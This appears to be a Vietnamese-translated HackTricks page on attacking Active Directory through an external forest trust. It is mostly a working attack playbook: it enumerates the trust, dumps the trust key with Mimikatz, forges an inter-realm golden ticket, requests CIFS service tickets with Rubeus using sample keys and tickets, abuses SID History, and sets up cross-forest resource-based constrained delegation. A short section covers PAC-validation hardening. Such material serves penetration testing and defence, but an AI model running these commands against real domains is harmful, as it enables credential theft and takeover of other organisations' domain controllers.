# <span class="translation-source-anchor" id="external-forest-domain---oneway-inbound-or-bidirectional"></span>Miền rừng bên ngoài - Một chiều (đến) hoặc hai chiều

{{#include ../../banners/hacktricks-training.md}}

Trong tình huống này, miền bên ngoài tin cậy bạn (hoặc hai bên tin cậy lẫn nhau), vì vậy bạn có thể giành được một mức độ truy cập nào đó vào miền đó.

## <span class="translation-source-anchor" id="enumeration"></span>Liệt kê

Trước tiên, bạn cần **liệt kê** **mối quan hệ tin cậy**:

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM

# Get name of DC of the other domain
Get-DomainComputer -Domain domain.external -Properties DNSHostName
dnshostname
-----------
dc.domain.external

# Groups that contain users outside of its domain and return its members
Get-DomainForeignGroupMember -Domain domain.external
GroupDomain             : domain.external
GroupName               : Administrators
GroupDistinguishedName  : CN=Administrators,CN=Builtin,DC=domain,DC=external
MemberDomain            : domain.external
MemberName              : S-1-5-21-3263068140-2042698922-2891547269-1133
MemberDistinguishedName : CN=S-1-5-21-3263068140-2042698922-2891547269-1133,CN=ForeignSecurityPrincipals,DC=domain,
                          DC=external

# Get name of the principal in the current domain member of the cross-domain group
ConvertFrom-SID S-1-5-21-3263068140-2042698922-2891547269-1133
DEV\External Admins

# Get members of the cros-domain group
Get-DomainGroupMember -Identity "External Admins" | select MemberName
MemberName
----------
crossuser

# Lets list groups members
## Check how the "External Admins" is part of the Administrators group in that DC
Get-NetLocalGroupMember -ComputerName dc.domain.external
ComputerName : dc.domain.external
GroupName    : Administrators
MemberName   : SUB\External Admins
SID          : S-1-5-21-3263068140-2042698922-2891547269-1133
IsGroup      : True
IsDomain     : True

# You may also enumerate where foreign groups and/or users have been assigned
# local admin access via Restricted Group by enumerating the GPOs in the foreign domain.

# Additional trust hygiene checks (AD RSAT / AD module)
Get-ADTrust -Identity domain.external -Properties SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation,ForestTransitive
```

> `SelectiveAuthentication`/`SIDFiltering*` giúp bạn nhanh chóng xác định liệu các đường tấn công lạm dụng xuyên rừng (RBCD, SIDHistory) có khả năng hoạt động mà không cần điều kiện tiên quyết bổ sung hay không.<sup>[[2]](#references)</sup>

Trong lần liệt kê trước đó, phát hiện người dùng **`crossuser`** thuộc nhóm **`External Admins`** , nhóm có **quyền quản trị** trên **DC của miền bên ngoài**.

## <span class="translation-source-anchor" id="initial-access"></span>Truy cập ban đầu

Nếu bạn **không thể** tìm thấy quyền truy cập **đặc biệt** nào của người dùng mình trong miền khác, bạn vẫn có thể quay lại Phương pháp luận AD và thử **nâng quyền từ một người dùng không có đặc quyền** (chẳng hạn như Kerberoasting):

Bạn có thể dùng **các hàm Powerview** để **liệt kê** **miền khác** bằng tham số `-Domain`, ví dụ như:

```bash
Get-DomainUser -SPN -Domain domain_name.local | select SamAccountName
```


{{#ref}}
./
{{#endref}}

## <span class="translation-source-anchor" id="impersonation"></span>Mạo danh

### <span class="translation-source-anchor" id="logging-in"></span>Đăng nhập

Dùng một phương thức thông thường với thông tin xác thực của người dùng có quyền truy cập vào miền bên ngoài, bạn sẽ có thể truy cập:

```bash
Enter-PSSession -ComputerName dc.external_domain.local -Credential domain\administrator
```

### <span class="translation-source-anchor" id="sid-history-abuse"></span>Lạm dụng SID History

Bạn cũng có thể lạm dụng [**SID History**](sid-history-injection.md) qua mối quan hệ tin cậy giữa các rừng.

Nếu người dùng được di chuyển **từ rừng này sang rừng khác** và **SID Filtering không được bật**, ta có thể **thêm một SID từ rừng kia**, và **SID** này sẽ được **thêm** vào **mã thông báo của người dùng** khi xác thực **xuyên qua mối quan hệ tin cậy**.

> [!WARNING]
> Xin nhắc lại, bạn có thể lấy khóa ký bằng
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.domain.local
> ```

Bạn có thể **ký bằng** khóa **được tin cậy** để tạo một **TGT mạo danh** người dùng của miền hiện tại.

```bash
# Get a TGT for the cross-domain privileged user to the other domain
Invoke-Mimikatz -Command '"kerberos::golden /user:<username> /domain:<current domain> /SID:<current domain SID> /rc4:<trusted key> /target:<external.domain> /ticket:C:\path\save\ticket.kirbi"'

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:C:\path\save\ticket.kirbi /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### <span class="translation-source-anchor" id="full-way-impersonating-the-user"></span>Mạo danh người dùng theo cách đầy đủ

```bash
# Get a TGT of the user with cross-domain permissions
Rubeus.exe asktgt /user:crossuser /domain:sub.domain.local /aes256:70a673fa756d60241bd74ca64498701dbb0ef9c5fa3a93fe4918910691647d80 /opsec /nowrap

# Get a TGT from the current domain for the target domain for the user
Rubeus.exe asktgs /service:krbtgt/domain.external /domain:sub.domain.local /dc:dc.sub.domain.local /ticket:doIFdD[...snip...]MuSU8= /nowrap

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:doIFMT[...snip...]5BTA== /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### <span class="translation-source-anchor" id="cross-forest-rbcd-when-you-control-a-machine-account-in-the-trusting-forest-no-sid-filtering--selective-auth"></span>RBCD xuyên rừng khi bạn kiểm soát tài khoản máy tính trong rừng tin cậy (không lọc SID / không xác thực chọn lọc)

Nếu principal ngoại vi (FSP) của bạn thuộc một nhóm có thể ghi đối tượng máy tính trong rừng tin cậy (ví dụ: `Account Operators`, nhóm cấp phát tùy chỉnh), bạn có thể cấu hình **Ủy quyền bị giới hạn dựa trên tài nguyên** trên máy chủ đích của rừng đó và mạo danh bất kỳ người dùng nào tại đó:

```bash
# 1) From the trusted domain, create or compromise a machine account (MYLAB$) you control
# 2) In the trusting forest (domain.external), set msDS-AllowedToAct on the target host for that account
Set-ADComputer -Identity victim-host$ -PrincipalsAllowedToDelegateToAccount MYLAB$
# or with PowerView
Set-DomainObject victim-host$ -Set @{'msds-allowedtoactonbehalfofotheridentity'=$sidbytes_of_MYLAB}

# 3) Use the inter-forest TGT to perform S4U to victim-host$ and get a CIFS ticket as DA of the trusting forest
Rubeus.exe s4u /ticket:interrealm_tgt.kirbi /impersonate:EXTERNAL\Administrator /target:victim-host.domain.external /protocol:rpc
```

Cách này chỉ hoạt động khi **SelectiveAuthentication bị tắt** và **bộ lọc SID** không loại bỏ SID mà bạn kiểm soát. Đây là một đường đi ngang nhanh, không cần giả mạo SIDHistory và thường bị bỏ sót khi rà soát mối quan hệ tin cậy.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="pac-validation-hardening"></span>Tăng cường xác thực PAC

Các bản cập nhật xác thực chữ ký PAC cho **CVE-2024-26248**/**CVE-2024-29056** bổ sung cơ chế bắt buộc ký trên vé liên rừng. Trong **chế độ tương thích**, các đường dẫn PAC/SIDHistory/S4U liên miền giả mạo vẫn có thể hoạt động trên các DC chưa được vá. Trong **chế độ thực thi**, dữ liệu PAC chưa được ký hoặc bị giả mạo khi đi qua quan hệ tin cậy giữa các forest sẽ bị từ chối, trừ khi bạn cũng nắm giữ khóa tin cậy của forest đích. Các thiết lập ghi đè trong registry (`PacSignatureValidationLevel`, `CrossDomainFilteringLevel`) có thể làm suy yếu cơ chế này khi chúng vẫn còn khả dụng.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Microsoft KB5037754 – Các thay đổi về xác thực PAC cho CVE-2024-26248 & CVE-2024-29056](https://support.microsoft.com/en-au/topic/how-to-manage-pac-validation-changes-related-to-cve-2024-26248-and-cve-2024-29056-6e661d4f-799a-4217-b948-be0a1943fef1)
- [2] [Đặc tả MS-PAC – Chi tiết về lọc SID và chuyển đổi claims](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/55fc19f2-55ba-4251-8a6a-103dd7c66280)

{{#include ../../banners/hacktricks-training.md}}
